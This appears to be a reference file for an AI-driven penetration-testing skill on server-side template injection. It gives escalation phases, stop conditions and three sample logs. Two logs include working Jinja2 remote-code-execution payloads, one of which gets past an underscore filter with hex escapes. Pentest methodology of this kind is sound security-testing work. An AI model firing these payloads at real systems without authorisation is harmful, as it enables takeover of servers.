# SSTI — Exploitation and Examples

Moved from `SKILL.md` to keep the main workflow under the skill-lint size limit. Use this file after the engine is identified.

## Phase 4: Exploitation

**Goal:** Determine maximum impact through progressive escalation.

**Only enter Phase 4 if Phase 2 confirmed template processing** — at least one payload produced a different response than baseline. Do not attempt exploitation if detection produced no signal.

Navigate to [exploitation.md](./exploitation.md) for engine-specific methodology.

### Escalation Steps (All Engines)

1. **Basic Expressions** — Confirm evaluation works
2. **Object Access** — Test sandbox restrictions
3. **Data Leakage** — Read config, environment, files
4. **Remote Code Execution** — Execute ONE command, then STOP

### Stop Conditions

| Condition | Action |
|-----------|--------|
| RCE confirmed | **STOP.** Report CRITICAL. |
| Data leak only | Report HIGH. Note RCE blocked. |
| Expression eval only | Report MEDIUM. Note sandbox. |
| Filters blocking | Refer to [bypass.md](./bypass.md), max 10 attempts |

---


## Few-Shot Examples

### Example 1: Jinja2 SSTI to RCE

```
[PHASE-1] Baseline
[STRING] SSTITESTPAYLOAD17 → Status: 200, Length: 4532
[REFLECTION] Immediate
[FILTERED-CHARS] None
[DECISION] Proceed to Phase 2

[PHASE-2] Confirmation
[ERROR-POLYGLOT] <%'${{/#{@}}%>{{ → 500 "jinja2.exceptions.TemplateSyntaxError"
[SIGNAL] Engine named in error — Jinja2
[CONFIRMATION]
  - {{7*7}} → 49 ✓
  - {{7*'7'}} → 7777777 ✓
  - {{config}} → <Config {'DEBUG': True}> ✓
[ENGINE] Jinja2
[CONTEXT] Code
[DECISION] Proceed to Phase 4

[PHASE-4] Exploitation → exploitation.md
[RCE] {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
[RESPONSE] uid=33(www-data)

[SSTI-CONFIRMED]
[PARAMETER] name
[ENGINE] Jinja2
[MAX-IMPACT] RCE
[SEVERITY] CRITICAL
[WORKING-PAYLOAD(S)]
  {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

### Example 2: Filtered Delimiters, Already in Code Context

```
[PHASE-1] Baseline
[STRING] SSTITESTPAYLOAD17 → Status: 200, Length: 2841
[REFLECTION] Immediate
[FILTERED-CHARS] { } blocked (403 on test)
[BYPASS] Tried URL encoding, alternate syntax ${7*7}, case variation — all blocked
[DECISION] All distinct bypass techniques exhausted → move to direct expression test

[PHASE-2] Confirmation
[DIRECT-EXPR] 7*7 → 49 ✓ (already in code context, delimiters not needed)
[SIGNAL] Expression evaluated — template processing confirmed
[DIRECT-TESTS]
  - 7*7 → 49 ✓
  - 7*'7' → 7777777 ✓ (Jinja2 behavior)
  - range(999999)|list → 6 second delay ✓
[ENGINE] Jinja2 (code context, delimiters filtered)
[DECISION] Proceed to Phase 4

[PHASE-4] Exploitation
[ATTEMPT] config.__class__... → Blocked (underscore filtered)
[BYPASS] Using hex: \x5f\x5fclass\x5f\x5f → Works
[RCE] config['\x5f\x5fclass\x5f\x5f']... → uid=33(www-data)

[SSTI-CONFIRMED]
[PARAMETER] input
[ENGINE] Jinja2 (code context)
[MAX-IMPACT] RCE
[SEVERITY] CRITICAL
[WORKING-PAYLOAD(S)]
  config['\x5f\x5fclass\x5f\x5f']['\x5f\x5finit\x5f\x5f']['\x5f\x5fglobals\x5f\x5f']['os'].popen('id').read()
[FILTERS-BYPASSED] Underscore filter via hex encoding (\x5f)
```

### Example 3: No Signal Anywhere — Negative Verdict

```
[PHASE-1] Baseline
[STRING] SSTITESTPAYLOAD17 → Status: 200, Length: 1203
[REFLECTION] Immediate
[FILTERED-CHARS] None
[DECISION] Proceed to Phase 2

[PHASE-2] Confirmation
[ERROR-POLYGLOT] <%'${{/#{@}}%>{{ → Reflected unchanged
[NON-ERROR] All 3 polyglots reflected unchanged
[DIRECT-EXPR] 7*7 → "7*7" (not 49)
[BREAKOUT] All 4 patterns reflected unchanged
[BLIND] No delay observed
[SIGNAL] Nothing — every payload returned identical to baseline
[DECISION] No signal → Phase 3

[SSTI-NEGATIVE]
[PARAMETER] search
[STEPS-RUN] Error polyglot, 3 non-error polyglots, direct expression, 4 breakout patterns, blind delay
[SIGNAL] Nothing — all responses identical to baseline
[CONCLUSION] No template processing detected. Parameter not vulnerable to SSTI.
```
